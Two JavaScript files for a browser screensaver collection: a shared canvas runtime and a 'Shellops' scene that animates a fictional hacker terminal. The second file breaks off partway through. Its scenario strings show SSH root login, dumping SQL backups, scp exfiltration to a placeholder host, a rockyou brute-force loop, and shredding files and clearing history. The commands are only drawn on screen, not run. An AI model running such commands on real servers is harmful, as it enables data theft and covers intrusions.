/* kit.js */
/* Screen Dreams — общий рантайм заставок.
 *
 * Любая заставка подключается так:
 *   <canvas id="canvas"></canvas>
 *   <script src="../_shared/kit.js"></script>
 *   <script src="script.js"></script>
 *
 * В script.js:
 *   SS.start({
 *     init(s) { ... },   // вызывается при старте и при каждом resize
 *     frame(s) { ... }   // вызывается каждый кадр, s.t — секунды, s.dt — шаг
 *   });
 *
 * Что даёт kit:
 *  - canvas с учётом devicePixelRatio (не мыло на retina/4K)
 *  - время в секундах вместо счётчика кадров (одинаковая скорость на любом FPS)
 *  - авто-пауза, когда вкладка скрыта
 *  - режим ?preview=1 → без контролов, ограничение кадров
 *  - адаптивное понижение качества, если не тянет
 *  - общие утилиты: случайные числа с сидом, шум, палитры, свечение, виньетка
 *  - контролы «Назад» / «Полный экран», Escape, watermark — вставляются сами
 */
(function () {
    'use strict';

    const DPR_CAP = 2;
    const PREVIEW_FPS = 30;

    /* ------------------------------------------------------------------ */
    /* Утилиты                                                             */
    /* ------------------------------------------------------------------ */

    const clamp = (v, a, b) => (v < a ? a : v > b ? b : v);
    const lerp = (a, b, t) => a + (b - a) * t;
    const smoothstep = (t) => {
        const x = clamp(t, 0, 1);
        return x * x * (3 - 2 * x);
    };
    const TAU = Math.PI * 2;

    /* Ошибка кадра: один раз сообщаем и неspam-им консоль. Сцены с GPU
     * могут падать в fallback по разным причинам — важно увидеть это. */
    function reportFrameError(e) {
        window.__sdFrameError = String(e && e.message ? e.message : e).slice(0, 300);
        if (window.SS && window.SS.gpu && window.SS.gpu.onError) {
            try { window.SS.gpu.onError(window.__sdFrameError); } catch (e2) { /* тихо */ }
        }
    }

    /** Генератор псевдослучайных чисел с сидом (mulberry32). */
    function rng(seed) {
        let a = seed >>> 0;
        return function () {
            a = (a + 0x6d2b79f5) >>> 0;
            let t = a;
            t = Math.imul(t ^ (t >>> 15), t | 1);
            t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
            return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
        };
    }

    /** Двумерный value-noise с плавной интерполяцией. Возвращает 0..1. */
    function makeNoise(seed) {
        const random = rng(seed);
        const size = 256;
        const table = new Float32Array(size * size);
        for (let i = 0; i < table.length; i++) table[i] = random();

        const at = (x, y) => table[((y & 255) << 8) + (x & 255)];

        function noise2(x, y) {
            const xi = Math.floor(x);
            const yi = Math.floor(y);
            const xf = smoothstep(x - xi);
            const yf = smoothstep(y - yi);
            const a = at(xi, yi);
            const b = at(xi + 1, yi);
            const c = at(xi, yi + 1);
            const d = at(xi + 1, yi + 1);
            return lerp(lerp(a, b, xf), lerp(c, d, xf), yf);
        }

        /** Фрактальный шум из нескольких октав. */
        noise2.fbm = function (x, y, octaves, lacunarity, gain) {
            let amp = 1;
            let freq = 1;
            let sum = 0;
            let norm = 0;
            const oct = octaves || 4;
            for (let i = 0; i < oct; i++) {
                sum += noise2(x * freq, y * freq) * amp;
                norm += amp;
                amp *= gain === undefined ? 0.5 : gain;
                freq *= lacunarity === undefined ? 2 : lacunarity;
            }
            return sum / norm;
        };

        return noise2;
    }

    const hsl = (h, s, l, a) =>
        a === undefined
            ? 'hsl(' + h + ',' + s + '%,' + l + '%)'
            : 'hsla(' + h + ',' + s + '%,' + l + '%,' + a + ')';

    /** HSL (h 0..360, s/l 0..100) → [r, g, b] 0..255. Для fallback-путей,
     * которым нужны пиксели ImageData, а не CSS-цвет. */
    function hsl2rgb(h, s, l) {
        const hh = ((h % 360) + 360) % 360;
        const ss = clamp(s, 0, 100) / 100;
        const ll = clamp(l, 0, 100) / 100;
        const c = (1 - Math.abs(2 * ll - 1)) * ss;
        const x = c * (1 - Math.abs(((hh / 60) % 2) - 1));
        const m = ll - c / 2;
        let r = 0, g = 0, b = 0;
        if (hh < 60) { r = c; g = x; }
        else if (hh < 120) { r = x; g = c; }
        else if (hh < 180) { g = c; b = x; }
        else if (hh < 240) { g = x; b = c; }
        else if (hh < 300) { r = x; b = c; }
        else { r = c; b = x; }
        return [
            Math.round((r + m) * 255),
            Math.round((g + m) * 255),
            Math.round((b + m) * 255)
        ];
    }

    /** Мягкое радиальное свечение. Аддитивное — само переключает режим. */
    function glow(ctx, x, y, radius, color, alpha) {
        if (radius <= 0) return;
        const prev = ctx.globalCompositeOperation;
        ctx.globalCompositeOperation = 'lighter';
        const grad = ctx.createRadialGradient(x, y, 0, x, y, radius);
        grad.addColorStop(0, color);
        grad.addColorStop(1, 'transparent');
        ctx.globalAlpha = alpha === undefined ? 1 : alpha;
        ctx.fillStyle = grad;
        ctx.beginPath();
        ctx.arc(x, y, radius, 0, TAU);
        ctx.fill();
        ctx.globalAlpha = 1;
        ctx.globalCompositeOperation = prev;
    }

    /** Затемнение по краям экрана — добавляет глубину плоским сценам. */
    function vignette(ctx, w, h, strength, color) {
        const s = strength === undefined ? 0.75 : strength;
        const grad = ctx.createRadialGradient(
            w * 0.5, h * 0.5, Math.min(w, h) * 0.25,
            w * 0.5, h * 0.5, Math.hypot(w, h) * 0.75
        );
        grad.addColorStop(0, 'transparent');
        grad.addColorStop(1, color || 'rgba(0,0,0,' + s + ')');
        ctx.fillStyle = grad;
        ctx.fillRect(0, 0, w, h);
    }

    /* ------------------------------------------------------------------ */
    /* Дешёвый блюр вместо ctx.filter                                      */
    /* ------------------------------------------------------------------ */

    /* ctx.filter = 'blur(Npx)' заставляет движок каждый кадр прогонять фильтр
     * по всему полотну. На полноэкранном слое это стоит десятки миллисекунд:
     * замеры давали 1-7 fps там, где без фильтра 50-60.
     *
     * Тот же результат дешевле: уменьшить картинку в несколько раз и
     * растянуть обратно с билинейной интерполяцией. Мягкость та же, цена —
     * копирование маленького буфера. Мелкие объекты (туманность-спрайт,
     * щупальце) по-прежнему идут через настоящий filter: там он дёшев.
     */
    const SOFT = new WeakMap();

    function installSoftBlur() {
        if (typeof CanvasRenderingContext2D === 'undefined') return;
        const proto = CanvasRenderingContext2D.prototype;
        const desc = Object.getOwnPropertyDescriptor(proto, 'filter');
        if (!desc || !desc.set) return;

        /* Режим: по умолчанию дешёвая подмена; ?blur=raw — честный filter,
         * ?blur=off — без размытия совсем (для замеров). */
        const Q = new URLSearchParams(location.search);
        const MODE = Q.get('blur') || 'soft';

        const BLUR_RE = /^blur\(\s*([\d.]+)px\s*\)$/;
        /* Перехватываем любой радиус. Мелкий blur(1px) на крупной фигуре тоже
         * дорог: замер aquarium давал 3 fps против 60 без фильтров. */
        const MIN_RADIUS = 0;
        Object.defineProperty(proto, 'filter', {
            configurable: true,
            get() {
                return desc.get.call(this);
            },
            set(value) {
                const m = typeof value === 'string' ? BLUR_RE.exec(value.trim()) : null;
                const radius = m ? parseFloat(m[1]) : 0;
                const st = SOFT.get(this) || { radius: 0, tmp: null, proj: null };
                if (MODE === 'raw') {
                    st.radius = 0;
                    SOFT.set(this, st);
                    desc.set.call(this, value);
                    return;
                }
                if (MODE === 'off') {
                    st.radius = 0;
                    SOFT.set(this, st);
                    desc.set.call(this, 'none');
                    return;
                }
                if (MODE === 'skip') {
                    /* Совсем без размытия: крупное пятно рисуется резко */
                    st.radius = 0;
                    SOFT.set(this, st);
                    desc.set.call(this, 'none');
                    return;
                }
                if (radius >= MIN_RADIUS) {
                    st.radius = radius;
                    SOFT.set(this, st);
                    desc.set.call(this, 'none');
                    return;
                }
                st.radius = 0;
                SOFT.set(this, st);
                desc.set.call(this, value);
            }
        });

        /* save/restore восстанавливают настоящий filter, но не наш архив
         * радиуса. Без этого сохранённый blur «протекал» на следующие
         * drawImage даже после restore — и полноэкранный слой попадал в
         * дорогую ветку. Держим стек сами. */
        const origSave = proto.save;
        const origRestore = proto.restore;
        const STACK = new WeakMap();
        proto.save = function softSave(...args) {
            const st = SOFT.get(this);
            const stack = STACK.get(this) || [];
            stack.push(st ? st.radius : 0);
            STACK.set(this, stack);
            return origSave.apply(this, args);
        };
        proto.restore = function softRestore(...args) {
            const r = origRestore.apply(this, args);
            const stack = STACK.get(this);
            const st = SOFT.get(this);
            if (stack && st) st.radius = stack.length ? stack.pop() : 0;
            return r;
        };

        const draw = proto.drawImage;

        /* Заливка и обводка с blur: настоящий фильтр на крупной фигуре стоит
         * как полноэкранный блюр (замер: 6 fps вместо 60). Рисуем резко —
         * полупрозрачные слои всё равно дают мягкий край. */
        for (const name of ['fill', 'stroke']) {
            const orig = proto[name];
            if (!orig) continue;
            proto[name] = function softPaint(...args) {
                const st = SOFT.get(this);
                if (!st || !st.radius) return orig.apply(this, args);
                return orig.apply(this, args);
            };
        }
        proto.drawImage = function softDrawImage(img, ...rest) {
            const st = SOFT.get(this);
            if (!st || !st.radius) return draw.apply(this, [img, ...rest]);

            /* Разбираем аргументы: 3, 5 или 9 штук */
            let sx = 0;
            let sy = 0;
            let sw = img.width;
            let sh = img.height;
            let dx;
            let dy;
            let dw;
            let dh;
            if (rest.length === 2) {
                dx = rest[0];
                dy = rest[1];
                dw = sw;
                dh = sh;
            } else if (rest.length === 4) {
                dx = rest[0];
                dy = rest[1];
                dw = rest[2];
                dh = rest[3];
            } else if (rest.length === 8) {
                sx = rest[0];
                sy = rest[1];
                sw = rest[2];
                sh = rest[3];
                dx = rest[4];
                dy = rest[5];
                dw = rest[6];
                dh = rest[7];
            } else {
                return draw.apply(this, [img, ...rest]);
            }
            if (!(dw > 0 && dh > 0) || !(sw > 0 && sh > 0)) return draw.apply(this, [img, ...rest]);

            /* Заметно ли это на кадре: пятно должно быть крупным */
            const cw = this.canvas.width;
            const ch = this.canvas.height;
            const big = Math.abs(dw) >= cw * 0.30 || Math.abs(dh) >= ch * 0.25;
            if (!big) {
                desc.set.call(this, 'blur(' + st.radius + 'px)');
                try {
                    return draw.apply(this, [img, ...rest]);
                } finally {
                    desc.set.call(this, 'none');
                }
            }

            /* Крупное пятно размывать незачем, если источник уже мелкий
             * (низкодетальный слой, растянутый на экран): интерполяция при
             * растяжении даёт ту же мягкость бесплатно. Настоящий блюр нужен
             * только когда источник детальный. */
            const srcDetail = Math.max(sw, sh) / Math.max(64, Math.abs(dw));
            if (srcDetail <= 0.5) {
                return draw.apply(this, [img, ...rest]);
            }

            /* Уменьшенная копия: во столько раз мельче, насколько крупный блюр */
            const factor = Math.min(8, Math.max(2, Math.round(st.radius / 2.5)));
            const tw = Math.max(1, Math.round(sw / factor));
            const th = Math.max(1, Math.round(sh / factor));
            let tmp = st.tmp;
            if (!tmp) {
                tmp = document.createElement('canvas');
                st.tmp = tmp;
            }
            if (tmp.width !== tw || tmp.height !== th) {
                tmp.width = tw;
                tmp.height = th;
            }
            const tctx = tmp.getContext('2d');
            tctx.globalCompositeOperation = 'copy';
            tctx.imageSmoothingEnabled = true;
            tctx.imageSmoothingQuality = 'low';
            tctx.drawImage(img, sx, sy, sw, sh, 0, 0, tw, th);
            tctx.globalCompositeOperation = 'source-over';

            const prevSmooth = this.imageSmoothingEnabled;
            this.imageSmoothingEnabled = true;
            /* 'high' в software-растре стоит как настоящий блюр: на полный
             * экран разница в разы, а на глаз её не видно */
            this.imageSmoothingQuality = 'low';
            draw.call(this, tmp, 0, 0, tw, th, dx, dy, dw, dh);
            this.imageSmoothingEnabled = prevSmooth;
        };
    }

    /** Готовые гармоничные палитры: массив [h, s, l]. */
    const PALETTES = {
        aurora: [[160, 90, 60], [190, 95, 62], [285, 70, 66], [140, 85, 55]],
        fire: [[8, 95, 60], [28, 100, 60], [45, 100, 65], [350, 90, 55]],
        ocean: [[200, 85, 55], [215, 80, 45], [185, 90, 62], [240, 60, 60]],
        neon: [[300, 100, 65], [195, 100, 60], [120, 100, 60], [55, 100, 62]],
        gold: [[42, 95, 62], [30, 90, 55], [52, 100, 70], [20, 80, 50]],
        mono: [[210, 25, 70], [210, 20, 55], [210, 15, 40], [210, 30, 80]],
        candy: [[330, 95, 68], [280, 85, 70], [200, 95, 68], [45, 100, 70]]
    };

    /** Палитра → массив CSS-цветов с сидом для выбора. */
    function paletteToColors(name, alpha) {
        const p = PALETTES[name] || PALETTES.aurora;
        return p.map((c) => hsl(c[0], c[1], c[2], alpha));
    }

    /* ------------------------------------------------------------------ */
    /* Разметка контролов                                                  */
    /* ------------------------------------------------------------------ */

    /* Предупреждение о fallback: пользователь должен видеть, почему GPU-сцена
     * работает не на полную (нет WebGPU/адаптера/контекста или шейдер не собрался),
     * а не гадать над молча упрощённой картинкой. В превью внутри галереи
     * не показываем — там мелко и мешает карточке. */
    function showFallbackNotice(reason, isShader) {
        if (document.querySelector('.sd-notice')) return;
        const style = document.createElement('style');
        style.textContent =
            '.sd-notice{position:fixed;left:50%;bottom:22px;transform:translateX(-50%);z-index:200;' +
            'max-width:min(620px,calc(100vw - 32px));padding:12px 16px;border-radius:10px;' +
            'background:rgba(30,22,8,.92);border:1px solid rgba(250,194,19,.45);color:#f4e9c8;' +
            'font:13px/1.45 system-ui,sans-serif;box-shadow:0 8px 30px rgba(0,0,0,.5);' +
            'pointer-events:none;text-align:center}' +
            '.sd-notice b{color:#fac213}';
        document.head.appendChild(style);
        const box = document.createElement('div');
        box.className = 'sd-notice';
        box.setAttribute('role', 'status');
        const title = isShader ? 'Ошибка GPU-шейдера' : 'WebGPU недоступен';
        const tail = isShader
            ? ' Сцена переключилась на упрощённый режим Canvas 2D.'
            : ' Сцена работает в упрощённом режиме Canvas 2D. Полная версия требует видеокарты и браузера с поддержкой WebGPU (Chrome/Edge 113+).';
        box.innerHTML = '<b>' + title + ':</b> ' + escapeText(reason) + '.' + tail;
        document.body.appendChild(box);
        /* Не висит вечно: через 14 секунд убираем, чтобы не мешать просмотру */
        setTimeout(function () { if (box.parentNode) box.parentNode.removeChild(box); }, 14000);
    }

    function escapeText(v) {
        return String(v == null ? '' : v).replace(/[&<>"']/g, function (c) {
            return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c];
        });
    }

    function injectChrome(isPreview, title) {
        if (isPreview) {
            document.body.classList.add('ss-preview');
            return;
        }
        const style = document.createElement('style');
        style.textContent =
            '.sd-controls{position:fixed;top:18px;left:18px;right:18px;display:flex;' +
            'justify-content:space-between;align-items:center;z-index:100;opacity:0;' +
            'transition:opacity .35s ease;pointer-events:none;font-family:system-ui,sans-serif}' +
            'body:hover .sd-controls{opacity:1;pointer-events:auto}' +
            '.sd-btn{background:rgba(255,255,255,.08);color:#fff;padding:10px 18px;border:1px solid rgba(255,255,255,.14);' +
            'border-radius:9px;cursor:pointer;font-size:13px;letter-spacing:.02em;text-decoration:none;' +
            'backdrop-filter:blur(12px);-webkit-backdrop-filter:blur(12px);transition:background .2s,border-color .2s}' +
            '.sd-btn:hover{background:rgba(255,255,255,.18);border-color:rgba(255,255,255,.35)}' +
            '.sd-title{color:rgba(255,255,255,.35);font-size:12px;letter-spacing:.18em;text-transform:uppercase}' +
            '.sd-mark{position:fixed;bottom:16px;right:20px;color:rgba(255,255,255,.18);font-size:12px;' +
            'font-family:ui-monospace,monospace;z-index:100;pointer-events:none;letter-spacing:.08em}';
        document.head.appendChild(style);

        const box = document.createElement('div');
        box.className = 'sd-controls';
        box.innerHTML =
            '<a class="sd-btn" href="../../index.html">&#8592; К галерее</a>' +
            '<span class="sd-title">' + (title || '') + '</span>' +
            '<button class="sd-btn" id="sdFullscreen">&#9974; Полный экран</button>';
        document.body.appendChild(box);

        const mark = document.createElement('div');
        mark.className = 'sd-mark';
        mark.textContent = 'GolubevOG';
        document.body.appendChild(mark);

        const btn = box.querySelector('#sdFullscreen');
        btn.addEventListener('click', () => SS.toggleFullscreen());
    }

    function toggleFullscreen() {
        if (!document.fullscreenElement) {
            const el = document.documentElement;
            const req = el.requestFullscreen || el.webkitRequestFullscreen;
            if (req) req.call(el);
        } else {
            const exit = document.exitFullscreen || document.webkitExitFullscreen;
            if (exit) exit.call(document);
        }
    }

    /* ------------------------------------------------------------------ */
    /* Рантайм                                                             */
    /* ------------------------------------------------------------------ */

    function start(config) {
        const params = new URLSearchParams(location.search);
        const isPreview = params.get('preview') === '1';

        const canvas = document.getElementById('canvas') || document.querySelector('canvas');
        if (!canvas) throw new Error('kit.js: не найден <canvas id="canvas">');

        /* GPU-сценам 2D-контекст не нужен и вреден: canvas с 2D-контекстом
         * нельзя перевести в webgpu-контекст (getContext вернёт null), и
         * сцена молча упадёт в fallback. Поэтому 2D-контекст создаётся
         * ЛЕНИВО — только когда сцена реально дошла до drawFallback (WebGPU
         * нет или initGPU упал). Раньше для GPU-сцен ctx был null навсегда,
         * и при отсутствии WebGPU все 36 GPU-сцен рисовали чёрный экран. */
        const wantsGPU = config.gpu === true;
        let ctx = wantsGPU ? null : canvas.getContext('2d', { alpha: false });
        let ctxDpr = 1;

        function ensure2d() {
            if (ctx) return ctx;
            try {
                ctx = canvas.getContext('2d', { alpha: false });
            } catch (e) {
                ctx = null;
            }
            if (ctx) ctx.setTransform(ctxDpr, 0, 0, ctxDpr, 0, 0);
            return ctx;
        }

        const s = {
            canvas: canvas,
            get ctx() {
                return ensure2d();
            },
            w: 0,
            h: 0,
            dpr: 1,
            t: 0,
            dt: 0,
            frameCount: 0,
            isPreview: isPreview,
            quality: 1,
            random: rng(Date.now() & 0xffffffff)
        };

        /* Размеры и DPR */
        let firstResize = true;
        function resize() {
            const cssW = window.innerWidth;
            const cssH = window.innerHeight;
            const dpr = Math.min(window.devicePixelRatio || 1, DPR_CAP) * s.quality;
            canvas.width = Math.round(cssW * dpr);
            canvas.height = Math.round(cssH * dpr);
            canvas.style.width = cssW + 'px';
            canvas.style.height = cssH + 'px';
            ctxDpr = dpr;
            if (ctx) ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
            s.w = cssW;
            s.h = cssH;
            s.dpr = dpr;
            if (config.init) config.init.call(config, s, firstResize);
            firstResize = false;
        }

        let resizeTimer = 0;
        window.addEventListener('resize', () => {
            clearTimeout(resizeTimer);
            resizeTimer = setTimeout(resize, 120);
        });

        /* Цикл */
        const minDt = 1 / 240;
        const maxDt = 1 / 20;
        const frameGate = isPreview ? 1000 / PREVIEW_FPS : 0;
        let lastTime = 0;
        let gateAcc = 0;
        let rafId = 0;
        let running = false;
        let slowFrames = 0;

        function loop(now) {
            if (!running) return;
            const raw = lastTime ? (now - lastTime) / 1000 : 1 / 60;
            lastTime = now;

            if (frameGate) {
                gateAcc += raw * 1000;
                if (gateAcc < frameGate) {
                    rafId = requestAnimationFrame(loop);
                    return;
                }
                gateAcc = 0;
            }

            const dt = clamp(raw, minDt, maxDt);
            s.dt = dt;
            s.t += isPreview ? dt * 0.6 : dt;
            s.frameCount++;

            if (config.frame) {
                try {
                    config.frame.call(config, s);
                } catch (e) {
                    /* Ошибка кадра не должна убивать цикл: один раз
                     * сообщаем и продолжаем — сцена сама решит, что делать. */
                    if (!s._frameErrShown) {
                        s._frameErrShown = true;
                        reportFrameError(e);
                    }
                }
            }

            /* GPU-сцена попробовала GPU и не смогла (или рисовала ошибку
             * шейдера): один раз показываем пользователю причину — иначе он
             * видит упрощённый fallback и не понимает, почему картинка «не та». */
            if (wantsGPU && !s._gpuNoticeShown && !isPreview) {
                const gpuApi = window.SS && window.SS.gpu;
                const gpuErr = gpuApi && gpuApi.failure ? gpuApi.failure() : null;
                const shaderErr = window.__sdShaderError;
                if (gpuErr) {
                    s._gpuNoticeShown = true;
                    showFallbackNotice(gpuErr, false);
                } else if (shaderErr && s.frameCount > 2) {
                    s._gpuNoticeShown = true;
                    showFallbackNotice(shaderErr, true);
                } else if (s.frameCount > 60 && !s._gpuReady) {
                    /* initGPU вернул false молча: WebGPU нет или адаптер не дали */
                    const supported = !!(gpuApi && gpuApi.supported && gpuApi.supported());
                    s._gpuNoticeShown = true;
                    showFallbackNotice(
                        supported
                            ? 'GPU-путь не запустился: видеокарта или WebGPU-адаптер недоступны'
                            : 'браузер не поддерживает WebGPU',
                        false
                    );
                }
            }

            // Адаптивное качество: если стабильно тормозит — снижаем DPR
            if (raw > 1 / 28) {
                slowFrames++;
                if (slowFrames > 90 && s.quality > 0.55) {
                    s.quality = Math.max(0.55, s.quality - 0.25);
                    slowFrames = 0;
                    resize();
                }
            } else if (slowFrames > 0) {
                slowFrames--;
            }

            rafId = requestAnimationFrame(loop);
        }

        function play() {
            if (running) return;
            running = true;
            lastTime = 0;
            rafId = requestAnimationFrame(loop);
        }

        function pause() {
            running = false;
            cancelAnimationFrame(rafId);
        }

        document.addEventListener('visibilitychange', () => {
            if (document.hidden) pause();
            else play();
        });

        /* Escape: сначала выход из фуллскрина, потом назад в галерею */
        document.addEventListener('keydown', (e) => {
            if (e.key === 'Escape') {
                if (document.fullscreenElement) {
                    const exit = document.exitFullscreen || document.webkitExitFullscreen;
                    if (exit) exit.call(document);
                } else {
                    window.location.href = '../../index.html';
                }
            }
            if (config.onKey) config.onKey(e, s);
        });

        if (config.onPointer !== false) {
            const send = (type) => (e) => {
                if (!config[type]) return;
                const rect = canvas.getBoundingClientRect();
                config[type].call(config, {
                    x: e.clientX - rect.left,
                    y: e.clientY - rect.top,
                    nx: (e.clientX - rect.left) / s.w,
                    ny: (e.clientY - rect.top) / s.h
                }, s);
            };
            canvas.addEventListener('pointermove', send('onPointerMove'));
            canvas.addEventListener('pointerdown', send('onPointerDown'));
            canvas.addEventListener('pointerup', send('onPointerUp'));
        }

        injectChrome(isPreview, config.title || document.title);
        document.title = config.title || document.title;

        /* 66 сцен вызывают clamp(...) в коде сцены (внутри drawFallback и
         * т.п.), но kit.js был IIFE и наружу clamp не отдавал. Даём SS.clamp,
         * а заодно кладём глобальные алиасы clamp/lerp/smoothstep — иначе
         * такие fallback-пути падали с ReferenceError. */
        try {
            if (typeof window.clamp === 'undefined') window.clamp = clamp;
            if (typeof window.lerp === 'undefined') window.lerp = lerp;
            if (typeof window.smoothstep === 'undefined') window.smoothstep = smoothstep;
        } catch (e) { /* тихо */ }

        resize();
        play();
        return s;
    }

    installSoftBlur();

    window.SS = {
        start: start,
        toggleFullscreen: toggleFullscreen,
        clamp: clamp,
        lerp: lerp,
        smoothstep: smoothstep,
        TAU: TAU,
        rng: rng,
        makeNoise: makeNoise,
        hsl: hsl,
        hsl2rgb: hsl2rgb,
        glow: glow,
        vignette: vignette,
        PALETTES: PALETTES,
        paletteToColors: paletteToColors
    };
})();

/* script.js */
/* Shellops — кто-то копается в чужом сервере. На экране консоль, в которую
 * сыплются команды с выводом: поиск файлов, копирование дампа, подбор ключа,
 * зачистка следов.
 *
 * Чем отличается от соседей по категории: здесь не абстрактный код и не
 * байты, а осмысленный сценарий с прогресс-барами, которые реально
 * заполняются на глазах, и с командами, которые логично продолжают друг
 * друга. Это история, а не дождь из символов.
 *
 * Как рисуется. Строки сценария — заранее собранные структуры: команда,
 * вывод, бар. Печать идёт посимвольно через отдельное полотно, бара
 * перерисовываются на основном canvas прямо по текущему состоянию, потому
 * что они живые.
 *
 * Слои: фон с окном → накопленный текст → живые бары → курсор → статус.
 */

/* Сценарий: каждый блок самодостаточен. kind:
 *   cmd   — команда, печатается посимвольно
 *   out   — вывод, печатается быстро
 *   bar   — прогресс-бар, заполняется в реальном времени
 *   ok    — итоговая строка с галочкой
 */
const SCENARIO = [
    { kind: 'cmd', text: 'ssh root@10.14.7.31 -p 2222' },
    { kind: 'out', text: 'Warning: Permanently added \'10.14.7.31\' to the list.' },
    { kind: 'ok', text: 'authenticated (password from ~/.notes)' },
    { kind: 'cmd', text: 'find / -name "*.sql" -size +10M 2>/dev/null' },
    { kind: 'out', text: '/srv/backup/orders_2024.sql' },
    { kind: 'out', text: '/srv/backup/clients_full.sql' },
    { kind: 'out', text: '/var/lib/pg/dump_all.sql.zst' },
    { kind: 'cmd', text: 'tar -czf /tmp/.x.tgz /srv/backup/orders_2024.sql' },
    { kind: 'bar', label: 'archiving', frames: 34 },
    { kind: 'ok', text: '/tmp/.x.tgz  (48.2 MB)' },
    { kind: 'cmd', text: 'scp -P 2222 /tmp/.x.tgz here@0.0.0.0:' },
    { kind: 'bar', label: 'upload', frames: 52 },
    { kind: 'ok', text: 'transfer complete  48.2 MB in 41s' },
    { kind: 'cmd', text: 'for k in $(cat rockyou.txt); do :; done' },
    { kind: 'bar', label: 'bruteforce', frames: 40 },
    { kind: 'out', text: 'candidate: summer2023' },
    { kind: 'out', text: 'candidate: qwerty!77' },
    { kind: 'ok', text: 'admin hash matched' },
    { kind: 'cmd', text: 'shred -u /tmp/.x.tgz && history -c' },
    { kind: 'ok', text: 'traces cleared' },
    { kind: 'cmd', text: 'exit' },
    { kind: 'out', text: 'Connection to 10.14.7.31 closed.' },
    { kind: 'spacer' }
];

SS.start({
    title: 'Shellops',

    init(s) {
        s.rnd = SS.rng(0x51ee);
        s.colors = {
            bg: '#05080a',
            frame: '#0b1418',
            chrome: 'rgba(90,200,160,0.22)',
            prompt: '#8ef5c0',
            cmd: '#d8ffe8',
            out: '#4a9a7c',
            ok: '#7ef0a8',
            warn: '#ffd479',
            dim: '#2f5f52',
            barBg: 'rgba(60,150,120,0.16)',
            barFill: '#5be3a8'
        };
        this.reset(s);
        this.layout(s);
    },

    reset(s) {
        s.lines = [];        // напечатанное: {text, tone, x}
        s.step = 0;          // текущий элемент сценария
        s.charPos = 0;       // символ в текущей команде
        s.phase = 'typing';  // typing | waiting | idle
        s.wait = 0;
        s.y = 0;
        s.x = 0;
        s.bars = {};         // активные бары по индексу строки
        s.barRows = [];
        s.typed = 0;
        s.idleT = 0;
    },

    layout(s) {
        const { w, h } = s;
        /* Окно терминала: чуть меньше экрана, со скруглением и тенью */
        s.margin = Math.round(Math.min(w, h) * 0.055);
        s.winX = s.margin;
        s.winY = s.margin;
        s.winW = w - s.margin * 2;
        s.winH = h - s.margin * 2;

        s.font = Math.max(11, Math.round(h * 0.0215));
        s.charW = s.font * 0.60;
        s.lineH = Math.round(s.font * 1.62);
        s.padX = s.winX + Math.round(s.font * 1.4);
        s.top = s.winY + Math.round(s.font * 4.4);   // под заголовком окна
        s.bottom = s.winY + s.winH - Math.round(s.font * 1.6);
        /* Справа узкая колонка мониторинга: терминал не должен занимать
         * всю ширину, иначе справа остаётся мёртвое поле. */
        s.sideW = Math.min(Math.round(s.winW * 0.26), s.font * 26);
        s.sideX = s.winX + s.winW - s.sideW - s.font;
        s.textW = s.winW - s.sideW - s.font * 2.4;
        s.cols = Math.max(24, Math.floor(s.textW / s.charW));

        if (!s.paper || Math.round(s.paper.width) !== Math.round(s.winW)) {
            s.paper = document.createElement('canvas');
            s.paper.width = Math.max(2, Math.round(s.winW));
            s.paper.height = Math.max(2, Math.round(s.top + s.winH));
            s.pctx = s.paper.getContext('2d');
            s.pctx.font = s.font + 'px ui-monospace, "Cascadia Mono", Consolas, monospace';
            s.pctx.textBaseline = 'top';
            s.x = s.padX;
            s.y = s.top;
            s.lines = [];
            s.barRows = [];
        }
    },

    /* ------------------------------------------------------------------ */
    /* Печать                                                              */
    /* ------------------------------------------------------------------ */

    put(s, text, tone, x) {
        const p = s.pctx;
        p.fillStyle = s.colors[tone] || s.colors.out;
        p.fillText(text, x === undefined ? s.x : x, s.y);
    },

    scroll(s) {
        if (s.y + s.lineH <= s.bottom) return;
        if (!s.scratch) {
            s.scratch = document.createElement('canvas');
            s.scratch.width = s.paper.width;
            s.scratch.height = s.paper.height;
            s.sctx = s.scratch.getContext('2d');
        }
        s.sctx.clearRect(0, 0, s.scratch.width, s.scratch.height);
        s.sctx.drawImage(s.paper, 0, 0);
        s.pctx.clearRect(0, 0, s.paper.width, s.paper.height);
        s.pctx.drawImage(s.scratch, 0, -s.lineH);
        s.pctx.clearRect(0, s.y - s.lineH, s.paper.width, s.lineH + 2);
        s.y -= s.lineH;
        /* Бары, которые уехали из вида, забыть: они живые и рисуются заново */
        for (const b of s.barRows) b.y -= s.lineH;
        if (s.barRows.length > 6) s.barRows.splice(0, s.barRows.length - 6);
    },

    nextLine(s) {
        s.y += s.lineH;
        s.x = s.padX;
        this.scroll(s);
    },

    /* Промпт: имя машины и ветка */
    prompt(s) {
        const p = s.pctx;
        const label = 'root@target:~# ';
        p.fillStyle = s.colors.dim;
        p.fillText(label, s.padX, s.y);
        s.x = s.padX + label.length * s.charW;
    },

    /* ------------------------------------------------------------------ */
    /* Сценарий                                                            */
    /* ------------------------------------------------------------------ */

    advance(s) {
        s.step++;
        s.charPos = 0;
        s.phase = 'typing';
        if (s.step >= SCENARIO.length) {
            /* Сценарий кончился — пауза и заново, но экран не чистим:
             * так выглядит, будто работа продолжается в той же сессии. */
            s.step = 0;
            s.charPos = 0;
        }
    },

    typeStep(s, budget) {
        /* Печатаем, пока есть бюджет символов и не кончилась строка */
        let guard = 0;
        while (budget > 0 && guard++ < 4000) {
            const step = SCENARIO[s.step];
            if (!step) {
                this.advance(s);
                return;
            }
            if (step.kind === 'spacer') {
                this.nextLine(s);
                this.advance(s);
                continue;
            }
            if (step.kind === 'bar') {
                /* Бар — отдельная сущность: его строка уже занята */
                const barY = s.y;
                s.barRows.push({
                    label: step.label,
                    y: barY,
                    total: step.frames,
                    p: 0,
                    done: false
                });
                this.nextLine(s);
                s.phase = 'waiting';
                s.wait = 0;
                return;
            }

            /* Строки cmd/out/ok печатаются посимвольно */
            if (s.charPos === 0) {
                if (step.kind === 'cmd') this.prompt(s);
                else s.x = s.padX;
            }
            const ch = step.text[s.charPos];
            const tone = step.kind === 'cmd' ? 'cmd' : step.kind === 'ok' ? 'ok' : 'out';
            this.put(s, ch, tone);
            s.x += s.charW;
            s.charPos++;
            budget--;
            s.typed++;

            if (s.charPos >= step.text.length) {
                if (step.kind === 'ok') {
                    /* Галочка в начале итоговой строки — перерисуем её */
                    s.pctx.fillStyle = s.colors.ok;
                    s.pctx.fillText('✓', s.padX - s.charW * 1.6, s.y);
                }
                this.nextLine(s);
                this.advance(s);
